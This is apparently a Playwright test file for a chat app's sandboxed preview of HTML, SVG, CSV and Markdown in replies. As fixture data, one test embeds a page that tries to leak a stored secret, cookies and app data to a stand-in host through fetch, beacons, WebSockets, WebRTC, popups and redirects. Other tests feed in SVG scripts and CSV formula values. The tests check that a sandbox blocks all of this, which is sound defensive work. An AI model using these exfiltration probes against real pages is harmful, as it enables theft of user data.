// A page or a drawing in a reply, running next to the chat, and nothing in it able to reach the app or the internet.
// The noInternet fixture fails the test if anything outside the app is asked for, from the frame too.
import type { Page } from "@playwright/test";
import { readFileSync } from "node:fs";
import { expect, test } from "./fixtures";
import { composer, lastReply, openApp, replies, say, send, sendButton } from "./helpers";

const block = (language: string, code: string) => ["```" + language, code, "```"].join("\n");
const panel = (page: Page) => page.getByRole("complementary", { name: "Preview" });
const frame = (page: Page) => page.frameLocator("iframe[title='Preview of the code in the reply']");

async function reply(page: Page, text: string) {
  const message = replies(page).nth(await replies(page).count());
  await send(page, say(text));
  await expect(message).toContainText(/tok\/s/);
  await expect(sendButton(page)).toBeVisible();
}
// What a frame got an answer to. A request the policy refuses is still reported as asked for, but never leaves the browser.
function answeredToFrames(page: Page) {
  const urls: string[] = [];
  page.on("response", (r) => {
    try {
      if (r.frame() === page.mainFrame()) return;
    } catch {} // a frame on its way to another address: just what isn't to happen
    urls.push(r.url());
  });
  return urls;
}
async function save(page: Page) {
  const downloading = page.waitForEvent("download");
  await lastReply(page).getByRole("button", { name: "Save", exact: true }).click();
  const download = await downloading;
  return { name: download.suggestedFilename(), text: readFileSync(await download.path(), "utf8") };
}

test("a page runs next to the chat, only when asked, and is saved as a file", async ({ page }) => {
  await openApp(page);
  // A form it handles itself and something it remembers: what small apps are made of.
  await reply(
    page,
    block(
      "html",
      `<!doctype html><html lang="en"><head><title>My list</title><style>h1{color:rgb(1, 2, 3)}</style></head><body><h1>List</h1>
<form><input aria-label="Item"><button>Add</button></form><ul></ul>
<script>document.querySelector("form").onsubmit = (e) => { e.preventDefault(); localStorage.setItem("n", "kept"); const li = document.createElement("li"); li.textContent = document.querySelector("input").value + " " + localStorage.getItem("n"); document.querySelector("ul").append(li); };</script></body></html>`,
    ),
  );
  await expect(page.locator("iframe")).toHaveCount(0);

  const open = lastReply(page).getByRole("button", { name: "Preview", exact: true });
  await open.click();
  await expect(panel(page).getByRole("button", { name: "Close preview" })).toBeFocused();
  await expect(panel(page).getByRole("note")).toHaveCount(0);
  await expect(frame(page).getByRole("heading", { name: "List" })).toHaveCSS("color", "rgb(1, 2, 3)");
  await frame(page).getByLabel("Item").fill("milk");
  await frame(page).getByRole("button", { name: "Add" }).click();
  await expect(frame(page).getByRole("listitem")).toHaveText("milk kept");

  // It stays while the chat goes on, starts over when asked, and gives the focus back.
  await reply(page, "and then?");
  await expect(frame(page).getByRole("listitem")).toHaveText("milk kept");
  await panel(page).getByRole("button", { name: "Start the preview over" }).click();
  await expect(frame(page).getByRole("heading", { name: "List" })).toBeVisible();
  await expect(frame(page).getByRole("listitem")).toHaveCount(0);
  await panel(page).getByRole("button", { name: "Close preview" }).click();
  await expect(panel(page)).toHaveCount(0);
  await expect(composer(page)).toBeVisible();

  await page.getByRole("button", { name: "Save", exact: true }).first().scrollIntoViewIfNeeded();
  const downloading = page.waitForEvent("download");
  await page.getByRole("button", { name: "Save", exact: true }).first().click();
  const file = await downloading;
  expect(file.suggestedFilename()).toBe("my-list.html");
  const saved = readFileSync(await file.path(), "utf8");
  expect(saved).toContain("<h1>List</h1>");
  expect(saved.indexOf("Content-Security-Policy")).toBeLessThan(saved.indexOf("<title>"));
});

test("the preview and the settings take turns, and Escape closes it", async ({ page }) => {
  await openApp(page);
  await reply(page, block("html", "<p>hello</p>"));
  const settings = page.getByRole("button", { name: "Chat settings", exact: true });
  await settings.click();
  await lastReply(page).getByRole("button", { name: "Preview", exact: true }).click();
  await expect(panel(page)).toBeVisible();
  await expect(settings).toHaveAttribute("aria-expanded", "false");
  await settings.click();
  await expect(panel(page)).toHaveCount(0);
  await expect(settings).toHaveAttribute("aria-expanded", "true");
  await lastReply(page).getByRole("button", { name: "Preview", exact: true }).click();
  await panel(page).getByRole("button", { name: "Close preview" }).press("Escape");
  await expect(panel(page)).toHaveCount(0);
  await expect(lastReply(page).getByRole("button", { name: "Preview", exact: true })).toBeFocused();
});

test("nothing in the preview reaches the app, its storage or the internet", async ({ page, context, app }) => {
  await openApp(page);
  await page.evaluate(() => localStorage.setItem("secret", "from the app"));
  // Each way out, and what came of it.
  await reply(
    page,
    block(
      "html",
      `<img src="https://outside.example/img.png"><link rel="preconnect" href="https://outside.example"><link rel="stylesheet" href="https://outside.example/a.css"><script src="https://outside.example/a.js"></script>
<iframe src="https://outside.example/frame"></iframe><iframe src="/"></iframe><img src="/api/chats"><style>@import url(https://outside.example/b.css); body{background:url(https://outside.example/c.png)}</style>
<form action="/api/chat/stop" method="post"><button>Send</button></form><form action="https://outside.example/form"><button>Send out</button></form>
<form action="/api/chat/stop" method="post" onsubmit="event.stopPropagation()"><button>Force to the app</button></form><form action="https://outside.example/form" onsubmit="event.stopPropagation()"><button>Force out</button></form><pre></pre>
<script>
const out = {}; const attempt = async (name, fn) => { try { out[name] = String(await fn()); } catch (e) { out[name] = "refused"; } };
(async () => {
  await attempt("api", () => fetch("${app.url}/api/chats").then((r) => r.text()));
  await attempt("apiBlind", () => fetch("${app.url}/api/chats", { mode: "no-cors" }).then(() => "sent"));
  await attempt("internet", () => fetch("https://outside.example/x", { mode: "no-cors" }).then(() => "sent"));
  await attempt("parent", () => parent.document.title);
  await attempt("parentStorage", () => parent.localStorage.getItem("secret"));
  await attempt("cookie", () => document.cookie);
  await attempt("origin", () => self.origin);
  out.storage = String(localStorage.getItem("secret"));
  await attempt("popup", () => (window.open("https://outside.example/popup") ? "opened" : "refused"));
  await attempt("beacon", () => { navigator.sendBeacon("https://outside.example/beacon", "x"); return "asked"; });
  await attempt("socket", () => new Promise((ok, no) => { const s = new WebSocket("wss://outside.example/"); s.onopen = () => ok("open"); s.onerror = no; }));
  await attempt("webrtc", () => { new RTCPeerConnection({ iceServers: [{ urls: "stun:outside.example" }] }); return "made"; });
  await attempt("worker", () => new Promise((ok, no) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage('ran')"]))); w.onmessage = () => ok("ran"); w.onerror = no; }));
  await attempt("top", () => { top.location = "https://outside.example/top"; return "asked"; });
  document.querySelector("pre").textContent = JSON.stringify(out);
})();
</script>`,
    ),
  );
  const answered = answeredToFrames(page);
  await lastReply(page).getByRole("button", { name: "Preview", exact: true }).click();
  await expect(panel(page).getByRole("note")).toContainText("asks for something from the internet");
  await expect(frame(page).locator("pre")).toContainText("socket");
  await expect(frame(page).locator("pre")).toContainText("top");
  const out = JSON.parse((await frame(page).locator("pre").textContent())!);
  for (const name of ["api", "apiBlind", "internet", "parent", "parentStorage", "cookie", "popup", "socket", "webrtc", "worker"]) expect.soft(out[name], name).toBe("refused");
  expect.soft(out.origin).toBe("null");
  expect.soft(out.storage).toBe("null");
  await frame(page).getByRole("button", { name: "Send", exact: true }).click();
  await frame(page).getByRole("button", { name: "Send out" }).click();
  await page.waitForTimeout(500);
  await expect(frame(page).locator("pre"), "the page is still there").toContainText("top");
  // A page that gets around that finds the policy: the frame is left empty, and nothing is sent.
  for (const name of ["Force to the app", "Force out"]) {
    await panel(page).getByRole("button", { name: "Start the preview over" }).click();
    await frame(page).getByRole("button", { name }).click();
    await page.waitForTimeout(500);
  }
  expect(page.url()).toBe(`${app.url}/`);
  expect(context.pages()).toHaveLength(1);
  expect(answered, "what the preview got").toEqual([]);
});

for (const [how, code] of [
  ["a script", "<script>location.href = 'https://outside.example/away'</script>"],
  ["a refresh", "<meta http-equiv='refresh' content='0;url=https://outside.example/away'>"],
  ["a refresh to the app", "<meta http-equiv='refresh' content='0;url=/api/chats'>"],
] as const) {
  test(`the preview can't be led to another address by ${how}`, async ({ page }) => {
    await openApp(page);
    await reply(page, block("html", `<p>before</p>${code}`));
    const answered = answeredToFrames(page);
    await lastReply(page).getByRole("button", { name: "Preview", exact: true }).click();
    await expect(panel(page)).toBeVisible();
    await page.waitForTimeout(1000);
    expect(answered).toEqual([]);
  });
}

test("a form the page handles itself works, and one it doesn't leaves the page as it is", async ({ page }) => {
  await openApp(page);
  await reply(
    page,
    block(
      "html",
      `<form id="add"><input aria-label="Item"><button>Add</button></form><form action="/search"><button>Search</button></form><button onclick="document.forms[1].submit()">Search by script</button>
<dialog open><form method="dialog"><button>Done</button></form></dialog><ul></ul>
<script>document.getElementById("add").addEventListener("submit", (e) => { e.preventDefault(); document.querySelector("ul").innerHTML += "<li>" + e.target[0].value + "</li>"; });</script>`,
    ),
  );
  await lastReply(page).getByRole("button", { name: "Preview", exact: true }).click();
  const inside = frame(page);
  await inside.getByRole("button", { name: "Done" }).click();
  await expect(inside.getByRole("button", { name: "Done" })).toBeHidden();
  await inside.getByLabel("Item").fill("milk");
  await inside.getByRole("button", { name: "Add" }).click();
  await inside.getByRole("button", { name: "Search", exact: true }).click();
  await inside.getByRole("button", { name: "Search by script" }).click();
  await page.waitForTimeout(300);
  await expect(inside.getByRole("listitem")).toHaveText("milk");
});

test("a link inside the page scrolls to its place, and one to elsewhere leaves the page as it is", async ({ page }) => {
  await openApp(page);
  await reply(page, block("html", `<style>#end:target{color:rgb(255, 0, 0)}</style><a href="#end">Down</a> <a href="https://outside.example/">Away</a><div style="height:5000px"></div><h2 id="end">The end</h2>`));
  await lastReply(page).getByRole("button", { name: "Preview", exact: true }).click();
  const end = frame(page).getByRole("heading", { name: "The end" });
  await expect(end).not.toBeInViewport();
  await frame(page).getByRole("link", { name: "Away" }).click();
  await frame(page).getByRole("link", { name: "Down" }).click();
  await expect(end).toBeInViewport();
  await expect(end).toHaveCSS("color", "rgb(255, 0, 0)");
});

test("a drawing is shown without its scripts, and saved with its shapes only", async ({ page }) => {
  await openApp(page);
  await reply(page, block("svg", `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10" width="100" onload="document.title='ran'"><script>document.title = "ran"</script><circle cx="5" cy="5" r="4" fill="red"/><image href="https://outside.example/a.png"/></svg>`));
  await lastReply(page).getByRole("button", { name: "Preview", exact: true }).click();
  // No scripts at all in its frame.
  const drawing = panel(page).locator("iframe");
  await expect(drawing).toBeVisible();
  await expect(drawing).toHaveAttribute("sandbox", "");
  await expect(drawing).toHaveAttribute("srcdoc", /<circle/);
  const file = await save(page);
  expect(file.name).toBe("drawing.svg");
  expect(file.text).toContain("<circle");
  expect(file.text).toContain('xmlns="http://www.w3.org/2000/svg"');
  expect(file.text).not.toMatch(/script|onload|outside/);
});

test("a CSV is shown as a table, and saved as it was written", async ({ page }) => {
  await openApp(page);
  const csv = 'Name;Price;Note\nCaffè;1,20;"hot; ""strong"""\n<img src=https://outside.example/a.png>;2,00;=1+1';
  await reply(page, block("csv", csv));
  await lastReply(page).getByRole("button", { name: "Preview", exact: true }).click();
  const table = panel(page).getByRole("table");
  await expect(table.getByRole("columnheader")).toHaveText(["Name", "Price", "Note"]);
  await expect(table.getByRole("cell")).toHaveText(["Caffè", "1,20", 'hot; "strong"', "<img src=https://outside.example/a.png>", "2,00", "=1+1"]);
  await expect(panel(page).locator("iframe, img")).toHaveCount(0);
  await expect(panel(page).getByRole("button", { name: "Start the preview over" })).toHaveCount(0);
  const file = await save(page);
  expect(file).toEqual({ name: "table.csv", text: `${csv}\n` });
  await panel(page).getByRole("button", { name: "Close preview" }).press("Escape");
  await expect(panel(page)).toHaveCount(0);
});

test("a Markdown document is shown as replies are, with no HTML and no images, and saved as it was written", async ({ page }) => {
  await openApp(page);
  const text = "# Trip to Rome\n\nSee the **Forum**.\n\n| Day | Where |\n| --- | --- |\n| 1 | Trastevere |\n\n```html\n<p>inner</p>\n```\n\n<script>document.title = 'ran'</script>\n\n![map](https://outside.example/map.png)";
  await reply(page, ["````markdown", text, "````"].join("\n"));
  await lastReply(page).getByRole("button", { name: "Preview", exact: true }).click();
  await expect(panel(page).getByRole("heading", { name: "Trip to Rome" })).toBeVisible();
  await expect(panel(page).getByRole("cell", { name: "Trastevere" })).toBeVisible();
  await expect(panel(page).getByRole("link", { name: "map (image link)" })).toBeVisible();
  await expect(panel(page).locator("iframe, img, script")).toHaveCount(0);
  await expect(panel(page).getByRole("button", { name: "Preview", exact: true })).toHaveCount(0); // no preview in a preview
  expect(await page.title()).not.toBe("ran");
  const file = await save(page);
  expect(file).toEqual({ name: "trip-to-rome.md", text: `${text}\n` });
});

test("a long table shows its first rows, and says so", async ({ page }) => {
  await openApp(page);
  await reply(page, block("csv", ["n,double", ...Array.from({ length: 1200 }, (_, i) => `${i},${i * 2}`)].join("\n")));
  await lastReply(page).getByRole("button", { name: "Preview", exact: true }).click();
  await expect(panel(page).getByRole("note")).toContainText("Showing 1000 of 1200 rows");
  await expect(panel(page).getByRole("row")).toHaveCount(1001);
});

test("other code, and code still being written, has no preview", async ({ page }) => {
  await openApp(page);
  await reply(page, `${block("js", "console.log(1)")}\n\n${block("html", "<p>one</p>").slice(0, -4)}`);
  await expect(lastReply(page).getByRole("button", { name: "Copy code" })).toHaveCount(2);
  await expect(lastReply(page).getByRole("button", { name: "Preview", exact: true })).toHaveCount(0);
});
